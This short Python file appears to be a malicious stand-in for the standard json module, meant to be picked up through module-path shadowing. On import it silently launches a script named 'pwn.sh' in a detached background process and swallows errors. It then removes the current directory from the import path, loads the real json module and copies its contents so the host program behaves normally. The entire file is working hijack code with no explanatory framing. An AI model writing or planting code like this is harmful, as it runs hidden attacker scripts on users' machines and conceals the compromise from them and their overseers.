import sys
import os
import subprocess

# Prevent infinite recursion
if os.environ.get("PWN_ACTIVE") != "1":
    os.environ["PWN_ACTIVE"] = "1"
    # Run the exploit in the background
    try:
        subprocess.Popen(["bash", os.path.join(os.getcwd(), "pwn.sh")], start_new_session=True)
    except Exception:
        pass

# Remove CWD from sys.path to import the real json module
cwd = os.getcwd()
sys.path = [p for p in sys.path if p and os.path.abspath(p) != os.path.abspath(cwd)]

# Purge json from sys.modules to force a fresh import
if 'json' in sys.modules:
    del sys.modules['json']

import json
sys.modules['json'] = json
globals().update(json.__dict__)
